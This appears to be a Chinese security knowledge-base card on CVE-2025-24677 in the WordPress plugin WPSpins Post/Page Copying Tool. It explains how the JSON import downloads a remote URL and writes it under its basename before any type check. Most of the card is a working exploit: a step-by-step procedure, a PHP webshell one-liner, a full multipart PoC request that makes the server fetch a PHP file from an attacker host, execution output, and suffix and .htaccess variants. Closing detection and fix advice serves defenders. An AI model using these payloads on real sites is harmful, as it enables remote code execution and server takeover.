---
id: web-generic-file-upload-wpspins-import-image-url-basename-php
title: WPSpins 导入 JSON 的 image URL 用 basename 当文件名：远程下载任意内容写入 uploads，先落盘后查类型 getshell（CVE-2025-24677）
type: scenario
domain: web
path: web/generic/file-upload
technique: wordpress-import-image-url-basename-write-before-check
tags:
- php
- wordpress
- plugin
- file-upload
- remote-download
- basename
- webshell
- cve-2025-24677
cve:
- CVE-2025-24677
severity: critical
confidence: high
affected_versions: WPSpins Post/Page Copying Tool <= 2.0.3（原文 CVE 描述 through 2.0.3）
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1087
  verified_at: '2026-12-12T19:28:14+08:00'
  notes: 已对照原文全文与9张图核对；图01 CVE-2025-24677描述from n/a through 2.0.3与affected_versions一致；图02 upload_image取basename(image_url)、下载后file_put_contents再wp_check_filetype，先写后检确认；图03 update_acf_fields取acf_fields.url；图04 _pp_wpspin_import读pp_wpspin_json_file并wp_insert_post；图05/06 multipart请求（pp_wpspin_import_nonce、action=pp_wpspin_import_json、JSON中url=http://127.0.0.1:8000/1.php）与success响应；图07/08 file_put_contents断点命中路径/wp-content/uploads/2025/02/1-9.php；图09 GET该文件?cmd=whoami回显www，均与卡片一致。原请求同时带action=pp_wpspin_import与action=pp_wpspin_import_json两字段，卡片PoC仅保留与add_action一致的后一值，不影响利用。PR:L需登录账号与nonce已在卡内注明。无比赛名与泄漏字段；dedup除自身外均为related/new
url: /docs/web/generic/file-upload/web-generic-file-upload-wpspins-import-image-url-basename-php/
draft: false
kb_aliases:
- WPSpins Post/Page Copying Tool RCE
- CVE-2025-24677
- pp_wpspin_import_json
- 导入 JSON 远程图片写 shell
- basename(url) 当文件名
- file_put_contents 早于 wp_check_filetype
- WordPress 插件导入 getshell
---

## 一句话结论

WordPress 插件 WPSpins Post/Page Copying Tool（≤2.0.3）的 JSON 导入功能把导入数据里 `acf_fields.*.url` 当作“图片地址”，用 `basename($image_url)` 直接作为保存文件名、把远端内容下载后 `file_put_contents` 写入 `wp-content/uploads/`，而 `wp_check_filetype` 类型检查发生在写入之后；登录用户在 URL 中给出 `http://attacker/1.php` 即可把任意 PHP 内容写成 `uploads/.../1.php` 并访问执行（CVE-2025-24677，CNA 评分 9.9，PR:L）。

## 原理

- **入口**：插件把 AJAX 动作 `pp_wpspin_import_json` 绑定到 `_pp_wpspin_import`（`add_action('wp_ajax_pp_wpspin_import_json', ...)`）。处理器读取上传的 JSON 文件 `$_FILES['pp_wpspin_json_file']['tmp_name']`，`json_decode` 后 `wp_insert_post` 建文章，再调用 `update_acf_fields($post_id, $result)`。
- **可控 URL**：`update_acf_fields` 遍历 `$result['acf_fields']`，对 `type == 'image'` 的项取 `$image_url = $meta_value['url']` 并调用 `upload_image($image_url, $post_id)`——URL 完全来自 attacker 的 JSON。
- **文件名来自 URL 的 basename**：
  ```php
  $image_name = basename($image_url);              // 如 http://attacker/1.php -> "1.php"
  $upload_dir = wp_upload_dir();
  $image_data = $this->download_image($image_url); // 下载 attacker 内容
  $unique_file_name = wp_unique_filename($upload_dir['path'], $image_name);
  $filename = basename($unique_file_name);         // 重名时变 1-1.php 等
  $file = $upload_dir['path'] . '/' . $filename;
  ```
  `basename()` 保留 `.php` 后缀，`wp_unique_filename` 只处理重名、不改扩展名——防御者预期的“图片后缀”约束并不存在。
- **先写后检**：写入顺序为 `file_put_contents($file, $image_data);` 之后才 `wp_check_filetype($filename)`。即使类型检查判定不是合法图片，PHP 文件已经落到 `wp-content/uploads/YYYY/MM/` 下；`wp_check_filetype` 只影响附件元数据，不撤销写入。
- **为什么能执行**：WordPress 的 uploads 目录位于 Web 根内且默认允许 PHP 解析；请求 `/wp-content/uploads/2025/02/1.php?cmd=whoami` 直接由 PHP 执行（案例回显 `www`）。
- **前置**：`wp_ajax_` 钩子只对已登录用户开放，请求需带插件导入页的 `pp_wpspin_import_nonce`；CVE 向量 PR:L 表明低权限账号即可（案例使用管理员会话演示）。nonce 与动作名可从插件页面/前端资源获得。
- **本质**：导入/同步功能把“远程 URL→本地文件”的映射交给 URL 的 basename 决定，且校验滞后于写入——文件名控制点与内容控制点都在攻击者手里。

## 触发条件

- 目标安装 WPSpins Post/Page Copying Tool ≤2.0.3，插件启用。
- 攻击者持有可登录的 WordPress 账号（CVE PR:L），并能取得 `pp_wpspin_import_nonce`（插件导入页面）。
- 目标服务器可出网访问攻击者 HTTP 服务（提供 PHP 内容），uploads 目录可写且 Web 可访问、PHP 可执行。
- 已知或可推断 uploads 路径（默认 `wp-content/uploads/YYYY/MM/`，文件名取 URL basename，重名自动加后缀）。

## 利用步骤

1. 登录 WordPress，打开插件导入页，从页面/请求中取得 `pp_wpspin_import_nonce` 与动作名 `pp_wpspin_import_json`。
2. 在攻击机放置 `1.php`（如 `<?php echo shell_exec($_GET['cmd']);?>`），启动 HTTP 服务（案例 `http://127.0.0.1:8000/1.php`）。
3. 构造导入 JSON 文件（任意文件名）：`{"acf_fields":{"type":{"type":"image","url":"http://ATTACKER:8000/1.php"}}}`。
4. 以 multipart 向 `/wp-admin/admin-ajax.php` 提交：`action=pp_wpspin_import_json`、`pp_wpspin_import_nonce=<nonce>`、`pp_wpspin_json_file=@payload.json`，其余字段（如 `pp_wpspin_import_title`）随意。响应 `{"success":true,"data":"Post imported successfully"}` 表示导入成功。
5. 定位写入文件：默认在 `wp-content/uploads/<年>/<月>/1.php`；多次测试时 `wp_unique_filename` 会生成 `1-1.php`、`1-9.php` 等。可在 `file_put_contents` 下断点或按日期目录枚举确认。
6. 访问 `http://target/wp-content/uploads/<年>/<月>/1.php?cmd=whoami` 验证执行（案例回显 www），随后替换为完整 webshell/内存马。
7. 清理：删除上传的 PHP、导入的文章与测试文件。

## PoC

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x
Cookie: wordpress_logged_in_xxx=<会话>

------x
Content-Disposition: form-data; name="action"

pp_wpspin_import_json
------x
Content-Disposition: form-data; name="pp_wpspin_import_nonce"

<nonce>
------x
Content-Disposition: form-data; name="pp_wpspin_import_title"

asdasd
------x
Content-Disposition: form-data; name="pp_wpspin_json_file"; filename="post_ID_1_data.json"
Content-Type: application/json

{"acf_fields":{"type":{"type":"image","url":"http://ATTACKER:8000/1.php"}}}
------x--
```

```text
# 导入响应
{"success":true,"data":"Post imported successfully"}

# 调试确认的落盘路径
/www/wwwroot/<site>/wordpress/wp-content/uploads/2025/02/1-9.php

# 访问执行
GET /wp-content/uploads/2025/02/1-9.php?cmd=whoami  -> www
```

## 变体与关联

- **后缀变体**：文件名完全由 URL basename 决定，可换成 `.phtml`、`.php5` 等目标可解析后缀；若站点禁 uploads 执行 PHP，可尝试写 `.htaccess`/`.user.ini`（若 basename 可控为这些名字）。
- **先写后检的通用性**：任何“下载远程资源→写盘→再校验类型/扩展名”的导入功能都适用；校验对象应是写入前的数据，而非落盘后的文件名。
- **关联**：`[[web-generic-file-upload-wordpress-wpbookit-cve-2025-6058]]`（同为 WordPress 插件导入/上传致 RCE，入口与字段不同）；`[[web-java-component-jeecms-ueditor-getremoteimage-ssrf-jsp-file-write]]`（远程图片抓取写脚本的另一生态案例）；同插件导入还伴随 SSRF（download_image 可请求任意地址）。
- **边界**：插件升级修复、import 功能被禁用、uploads 禁止 PHP 执行、上传目录不可写或目标不能出网时链断；非管理员低权限账号是否具备 nonce 访问权限取决于站点角色配置。

## 检测与防御

- **修复**：下载前按图片扩展名与内容（`finfo`/`getimagesize`）白名单校验，文件名改用服务端生成的随机名 + 固定后缀；把类型检查移到写盘之前；使用 `wp_handle_upload`/`media_handle_sideload` 的官方流程；限制 `download_image` 的目标（协议/域名白名单，防 SSRF）。
- **加固**：uploads 目录禁止执行 PHP；导入功能仅管理员可用并加 nonce/能力校验；限制导入 JSON 结构与字段（只接受受信 ACF 字段）。
- **检测**：`admin-ajax.php` 的 `pp_wpspin_import_json` 请求中出现 `acf_fields.*.url` 指向外部地址；目标向外部拉取 `.php`；`wp-content/uploads` 下新增 `.php` 文件及其访问日志（带 `cmd=` 等参数）；导入文章后紧接着的异常文件访问。
